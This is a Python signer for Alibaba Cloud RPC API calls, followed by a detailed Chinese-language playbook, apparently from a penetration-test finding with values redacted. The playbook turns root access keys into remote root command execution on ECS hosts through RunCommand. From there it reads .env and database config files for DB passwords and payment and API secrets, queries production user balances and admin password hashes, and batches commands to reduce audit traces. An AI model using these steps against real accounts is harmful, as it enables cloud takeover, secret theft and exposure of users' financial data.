#!/usr/bin/env python3
# 阿里云 RPC 只读调用器（无 SDK）
import sys, hmac, hashlib, base64, uuid, json, urllib.parse, urllib.request, datetime, time
AK = sys.argv[1]; SK = sys.argv[2]
endpoint = sys.argv[3]; action = sys.argv[4]; version = sys.argv[5]
p = {'Action': action, 'Version': version, 'Format': 'JSON', 'AccessKeyId': AK,
     'SignatureMethod': 'HMAC-SHA1', 'SignatureVersion': '1.0',
     'SignatureNonce': str(uuid.uuid4()),
     'Timestamp': datetime.datetime.utcnow().strftime('%Y-%m-%dT%H:%M:%SZ')}
for a in sys.argv[6:]:
    k, v = a.split('=', 1); p[k] = v
q = '&'.join('%s=%s' % (urllib.parse.quote(k, safe=''), urllib.parse.quote(str(v), safe=''))
             for k, v in sorted(p.items()))
sig = base64.b64encode(hmac.new((SK + '&').encode(),
                                ('GET&%2F&' + urllib.parse.quote(q, safe='')).encode(),
                                hashlib.sha1).digest()).decode()
url = 'https://%s/?Signature=%s&%s' % (endpoint, urllib.parse.quote(sig, safe=''), q)
for i in range(8):  # ecs/rds 的 TLS 偶发 EOF，必须重试
    try:
        r = urllib.request.urlopen(url, timeout=20)
        print(r.status, r.read().decode()); break
    except urllib.error.HTTPError as e:
        print('HTTP', e.code, e.read().decode()); break
    except Exception as e:
        if i == 7: print('ERR', e)
        time.sleep(2)

# OSS 签名（v1）：StringToSign = "GET\n\n\n<Date>\n/<bucket>/<key>"，仅 acl/uploads/policy 等子资源追加 ?sub
# RunCommand 后必须 DescribeInvocationResults(IncludeOutput=true)，Output 字段是 base64。

# ============================================================
# 续接：从 root 命令回显 → 生产库数据面（finding#563 实测，脱敏）
# ============================================================
#
# 0) 定级 / 授权面
#    - GetCallerIdentity 的 Arn 以 :root 结尾 = 主账号（账户级完全控制权）
#    - RAM ListUsers 为空 = 账号下无子用户，排除“这只是插件专用受限 key”的假设
#    - 若为 RAM 子用户但策略含 ecs:RunCommand / ecs:DescribeInvocationResults，
#      第 3-4 步照样能打，不要因为不是 root 就放弃
#
# 1) 目标实例
#    ecs.aliyuncs.com DescribeInstances 2014-05-26 RegionId=<region> PageSize=100
#    → 记 InstanceId / InstanceName / PublicIpAddress / VpcAttributes.PrivateIpAddress
#    生产库通常只在内网，因此必须选“同时能出公网、又在 VPC 内”的那台宿主机做跳板
#
# 2) 云助手在线
#    DescribeCloudAssistantStatus（v3）→ CloudAssistantStatus=true 且 LastHeartbeatTime 新鲜
#    否则 RunCommand 会一直 Pending，别在这台机器上耗时间
#
# 3) 取应用配置（一条命令拿全，减少调用次数=减少审计痕迹）
#    CMD='hostname; id; uname -a; \
#         ls -la /www/wwwroot; \
#         cat /www/wwwroot/<site>/.env; \
#         sed -n "1,60p" /www/wwwroot/<site>/application/database.php'
#    printf '%s' "$CMD" | base64 -w0
#    RunCommand: Type=RunShellScript ContentEncoding=Base64 Timeout=60
#    DescribeInvocationResults: InvokeId + InstanceId + ContentEncoding=PlainText
#    判据三件套：InvocationStatus=Success / ExitCode=0 / Username=root
#
#    .env 里通常同时躺着（本条实测均有，值已脱敏）：
#      db hostname / database / username / password（FastAdmin 常在 application/database.php）
#      AVATA_API_KEY / AVATA_API_SECRET（文昌链）
#      YEEPAY_PRIVATE_KEY / 商户号（易宝 YOP，见同库 id 726）
#      USDT_API_SECRET（自建收付通道）
#    这些上游密钥各自单独验活，不要混在云 API 里一起判。
#
# 4) 读生产库 —— 关键：不要在本机直连 RDS 公网
#    实测：本机直连 <rds-public-ip>:3306 超时（ERROR 2003），因为 RDS 白名单只含
#    VPC 网段（如 172.16.0.0/12）与少量办公 IP；而业务 ECS 天然在白名单内。
#    正确姿势是把 mysql 命令塞进 RunCommand，在宿主机上执行：
#    CMD="mysql -h <rds-internal-host> -u <user> -p'<pass>' <db> -e \"
#         SELECT COUNT(*) FROM fa_users;
#         SELECT COUNT(*),SUM(money) FROM fa_users WHERE money>0;
#         SELECT COUNT(*) FROM fa_wallet_billing_details;
#         SELECT type,status,COUNT(*) FROM fa_wallet_billing_details WHERE type=4 GROUP BY status;
#         SELECT id,username,LEFT(password,8),salt FROM fa_admin;
#         SHOW GRANTS FOR CURRENT_USER();\""
#    若本机有 mysql 客户端但直连不通，也先确认是不是白名单问题：RDS
#    DescribeDBInstanceIPArrayList 能看到实际白名单网段。
#
# 5) 数据面判据（FastAdmin fa_ 前缀，可直接照抄）
#    fa_users                 会员主表：mobile / real_name / money / create_time
#    fa_wallet_billing_details 资金流水：type=4 为提现（status 1 待处理 / 2 已通过 / 3 失败 / 4 其他）
#    fa_admin                 后台账号：password = md5(md5(明文)+salt)，salt 为 6 位
#    SHOW GRANTS              GRANT ALL PRIVILEGES ON `<db>`.*  → 即可写（改余额/改提现单）
#    定级口径：只读计数+余额合计 = 数据面完全暴露（critical）；
#              ALL PRIVILEGES 只说明“能写”，未实际写库就不要写成已改账。
#
# 6) 常见坑
#    - ecs.aliyuncs.com 的 TLS 会被部分出口 reset（SSL UNEXPECTED_EOF）→ 重试 2-4 次
#    - RunCommand/DescribeInvocationResults 必须用 OpenAPI 3（ACS3-HMAC-SHA256，POST，
#      SignedHeaders 与实际头严格一致、x-acs-content-sha256=sha256(body) 的 hex），
#      v1 RPC 网关不路由这两个 action
#    - DescribeInvocationResults 单次回读约 24KB；大文件用 sed -n 'a,bp' 分段
#    - CommandContent 一律 Base64，避免引号/换行/$ 被截断
#    - InvalidAccessKeyId.Inactive / Forbidden.AccessKeyDisabled = 密钥有效但已被禁用，
#      记录处置时间线即可，别误判成“密钥不存在”或“签名写错”
#    - 报告与知识库中 AK/SK、DB 口令、商户私钥、password/salt 一律 <REDACTED>